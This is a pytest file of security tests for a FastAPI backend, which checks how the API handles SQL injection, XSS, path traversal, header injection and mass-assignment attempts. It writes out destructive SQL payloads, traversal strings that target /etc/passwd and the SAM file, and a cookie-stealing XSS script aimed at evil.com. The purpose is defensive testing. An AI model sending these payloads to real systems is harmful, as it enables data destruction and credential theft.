"""Security tests for injection vulnerabilities.

Tests for SQL injection, XSS, command injection, and other injection attacks.
"""

import pytest
from fastapi.testclient import TestClient
from sqlmodel import Session

from celestscope_backend.core.config import settings
from celestscope_backend.core.limiter import limiter
from celestscope_backend.db.user import create_user
from celestscope_backend.models import User
from celestscope_backend.models.user import UserCreate, UserRole
from celestscope_backend.tests.testing_utils.user import authentication_token_from_email
from celestscope_backend.tests.testing_utils.utils import (
    random_email,
    random_lower_string,
)


def create_authenticated_user(
    client: TestClient, db_session: Session
) -> tuple[User, dict[str, str]]:
    """Helper to create a user and get auth token."""
    email = random_email()
    password = random_lower_string()
    user_create = UserCreate(
        email=email,
        password=password,
        is_active=True,
        is_verified=True,
        role=UserRole.FREE,
    )
    user = create_user(session=db_session, user_create=user_create)
    headers = authentication_token_from_email(
        client=client, email=email, db_session=db_session
    )
    return user, headers


class TestSQLInjection:
    """Tests for SQL injection vulnerabilities."""

    # SQL injection payloads to test
    SQL_INJECTION_PAYLOADS = (
        "'; DROP TABLE users; --",
        "1' OR '1'='1",
        "1; SELECT * FROM users --",
        "' UNION SELECT password FROM users --",
        "1' AND SLEEP(5) --",
        "' OR 1=1 --",
        "admin'--",
        "'; TRUNCATE TABLE monitorings; --",
        "1; UPDATE users SET is_admin=true WHERE email='attacker@test.com'; --",
    )

    def test_sql_injection_in_login_email(self, client: TestClient) -> None:
        """Test SQL injection in login email field."""
        for payload in self.SQL_INJECTION_PAYLOADS:
            limiter.reset()  # Reset between payloads to avoid rate limit masking
            r = client.post(
                f"{settings.API_V1_STR}/login/access-token",
                data={"username": payload, "password": "password"},
            )
            # Should return 401 (invalid credentials) or 422 (validation error)
            # NOT 500 (server error indicating SQL execution)
            assert r.status_code in [401, 422], (
                f"SQL injection payload '{payload}' caused unexpected response: {r.status_code}"
            )

    def test_sql_injection_in_search_params(
        self, client: TestClient, db_session: Session
    ) -> None:
        """Test SQL injection in search/filter query parameters."""
        user, headers = create_authenticated_user(client, db_session)

        # Testing in monitoring name search (if implemented)
        for payload in self.SQL_INJECTION_PAYLOADS:
            r = client.get(
                f"{settings.API_V1_STR}/monitorings/",
                headers=headers,
                params={"search": payload, "name": payload},
            )
            # Should succeed with empty results or ignore invalid params
            # NOT cause a 500 error
            assert r.status_code != 500, (
                f"SQL injection in search param caused server error: {payload}"
            )

    def test_sql_injection_in_monitoring_name(
        self, client: TestClient, db_session: Session
    ) -> None:
        """Test that SQL in monitoring name is treated as literal text."""
        user, headers = create_authenticated_user(client, db_session)

        for _idx, payload in enumerate(self.SQL_INJECTION_PAYLOADS[:3]):  # Test first 3
            data = {
                "name": payload,
                "monitoring_type": "NATURAL_LANGUAGE",
                "monitoring_definition": "Test monitoring",
                "aois": [],
            }
            r = client.post(
                f"{settings.API_V1_STR}/monitorings/",
                headers=headers,
                json=data,
            )
            # Should either create with literal name or reject
            # NOT execute SQL
            assert r.status_code != 500, (
                f"SQL injection in name caused server error: {payload}"
            )

    def test_sql_injection_in_password_reset(self, client: TestClient) -> None:
        """Test SQL injection in password reset email field."""
        for payload in self.SQL_INJECTION_PAYLOADS:
            limiter.reset()  # Reset between payloads to avoid rate limit masking
            r = client.post(f"{settings.API_V1_STR}/password-recovery/{payload}")
            # Should return 200 (generic response) or 422 (validation error)
            assert r.status_code in [200, 422], (
                f"SQL injection payload caused unexpected response: {payload}, got {r.status_code}"
            )


class TestXSSVulnerabilities:
    """Tests for Cross-Site Scripting vulnerabilities."""

    XSS_PAYLOADS = (
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "javascript:alert('XSS')",
        "<svg onload=alert('XSS')>",
        "'\"><script>alert('XSS')</script>",
        "<body onload=alert('XSS')>",
        "<iframe src=\"javascript:alert('XSS')\">",
        "{{constructor.constructor('alert(1)')()}}",  # Template injection
    )

    def test_xss_in_user_name(self, client: TestClient, db_session: Session) -> None:
        """Test that XSS payloads in user name are properly escaped."""
        user, headers = create_authenticated_user(client, db_session)

        for payload in self.XSS_PAYLOADS:
            r = client.patch(
                f"{settings.API_V1_STR}/users/me",
                headers=headers,
                json={"full_name": payload},
            )
            # Should either accept and escape, or reject
            assert r.status_code != 500

            if r.status_code == 200:
                # If stored, verify it's returned as literal (not executed)
                user_data = r.json()
                # The name should be stored literally
                assert user_data.get("full_name") == payload or payload in str(
                    user_data.get("full_name", "")
                )

    def test_xss_in_monitoring_name(
        self, client: TestClient, db_session: Session
    ) -> None:
        """Test that XSS payloads in monitoring name are properly handled."""
        user, headers = create_authenticated_user(client, db_session)

        for idx, payload in enumerate(self.XSS_PAYLOADS[:3]):  # Test first 3
            data = {
                "name": payload,
                "monitoring_type": "NATURAL_LANGUAGE",
                "monitoring_definition": f"Test monitoring {idx}",
                "aois": [],
            }
            r = client.post(
                f"{settings.API_V1_STR}/monitorings/",
                headers=headers,
                json=data,
            )
            # Should handle gracefully
            assert r.status_code != 500

    def test_xss_in_monitoring_definition(
        self, client: TestClient, db_session: Session
    ) -> None:
        """Test that XSS payloads in monitoring definition are handled."""
        user, headers = create_authenticated_user(client, db_session)

        payload = (
            "<script>document.location='http://evil.com/'+document.cookie</script>"
        )
        data = {
            "name": "Test Monitoring",
            "monitoring_type": "NATURAL_LANGUAGE",
            "monitoring_definition": payload,
            "aois": [],
        }
        r = client.post(
            f"{settings.API_V1_STR}/monitorings/",
            headers=headers,
            json=data,
        )
        # Should store literally or sanitize
        assert r.status_code != 500


class TestPathTraversal:
    """Tests for path traversal vulnerabilities."""

    PATH_TRAVERSAL_PAYLOADS = (
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32\\config\\sam",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "....//....//....//etc/passwd",
        "/etc/passwd",
        "file:///etc/passwd",
    )

    def test_path_traversal_in_scene_url(
        self, client: TestClient, db_session: Session
    ) -> None:
        """Test that path traversal attempts in URLs are handled safely."""
        _, headers = create_authenticated_user(client, db_session)

        for payload in self.PATH_TRAVERSAL_PAYLOADS:
            # Test as a query parameter if applicable
            r = client.get(
                f"{settings.API_V1_STR}/monitorings/",
                headers=headers,
                params={"file": payload},
            )
            # Should not cause server errors
            assert r.status_code != 500


class TestHeaderInjection:
    """Tests for HTTP header injection vulnerabilities."""

    def test_crlf_injection_in_headers(self, client: TestClient) -> None:
        """Test that CRLF injection in custom headers is prevented."""
        crlf_payloads = [
            "value\r\nX-Injected-Header: malicious",
            "value\r\n\r\n<script>alert('XSS')</script>",
            "value%0d%0aX-Injected: header",
        ]

        for payload in crlf_payloads:
            # Test in Authorization header (if custom headers are logged/processed)
            r = client.get(
                f"{settings.API_V1_STR}/health/",
                headers={"X-Custom-Header": payload},
            )
            # Should not cause server error
            assert r.status_code != 500


class TestMassAssignment:
    """Tests for mass assignment vulnerabilities."""

    def test_cannot_mass_assign_internal_fields_on_user(
        self, client: TestClient, db_session: Session
    ) -> None:
        """Test that internal-only fields cannot be set via API."""
        user, headers = create_authenticated_user(client, db_session)

        internal_fields = {
            "id": str(user.id),  # Try to change ID
            "hashed_password": "new_hash",
            "is_active": False,
            "is_verified": False,
            "created_at": "2020-01-01T00:00:00Z",
            "failed_login_attempts": 100,
            "locked_until": "2099-01-01T00:00:00Z",
        }

        client.patch(
            f"{settings.API_V1_STR}/users/me",
            headers=headers,
            json=internal_fields,
        )

        # Refresh user to check actual values
        db_session.refresh(user)

        # Internal fields should not be modified
        assert user.is_active is True
        assert user.is_verified is True
        assert user.failed_login_attempts == 0
        assert user.locked_until is None


class TestInputValidation:
    """Tests for input validation security."""

    def test_oversized_input_rejected(
        self, client: TestClient, db_session: Session
    ) -> None:
        """Test that extremely large inputs are rejected."""
        user, headers = create_authenticated_user(client, db_session)

        # Very large name
        large_name = "A" * 100000
        r = client.patch(
            f"{settings.API_V1_STR}/users/me",
            headers=headers,
            json={"full_name": large_name},
        )
        # Should be rejected or truncated, not cause memory issues
        assert r.status_code in [200, 400, 413, 422]

    @pytest.mark.xfail(
        reason="SECURITY FINDING: Null bytes in input cause PostgreSQL DataError (500 response). "
        "Database defensively rejects the query, but application should sanitize input first.",
        strict=False,
    )
    def test_null_byte_injection(self, client: TestClient, db_session: Session) -> None:
        """Test that null bytes in input are handled safely.

        SECURITY FINDING: The application passes null bytes directly to the database,
        which causes a PostgreSQL DataError. While the database rejects the malicious
        input, the application should sanitize input before it reaches the database
        to return a proper 400/422 response instead of 500.
        """
        _, headers = create_authenticated_user(client, db_session)

        null_payloads = [
            "test\x00injection",
            "test%00injection",
            "test\u0000injection",
        ]

        for payload in null_payloads:
            r = client.patch(
                f"{settings.API_V1_STR}/users/me",
                headers=headers,
                json={"full_name": payload},
            )
            # Should handle gracefully (accept/reject/sanitize/rate-limit)
            assert r.status_code != 500

    @pytest.mark.xfail(
        reason="SECURITY FINDING: Null bytes in username cause PostgreSQL DataError (500 response). "
        "Database defensively rejects the query, but application should sanitize input first.",
        strict=False,
    )
    def test_unicode_normalization_attacks(self, client: TestClient) -> None:
        """Test handling of tricky unicode characters.

        SECURITY FINDING: Null characters (\u0000) cause PostgreSQL to reject the query
        with a DataError. The application should sanitize input before database access.
        """
        unicode_payloads = [
            "admin\u0000",  # Null character - causes PostgreSQL DataError
            "admin\u200b",  # Zero-width space
            "admin",  # Normal admin for comparison
            "admin\ufeff",  # BOM character
        ]

        for payload in unicode_payloads:
            limiter.reset()  # Reset between payloads to avoid rate limit masking
            r = client.post(
                f"{settings.API_V1_STR}/login/access-token",
                data={"username": payload, "password": "password"},
            )
            # Should handle gracefully without server errors
            assert r.status_code in [401, 422], (
                f"Unicode payload caused unexpected response: {r.status_code}"
            )
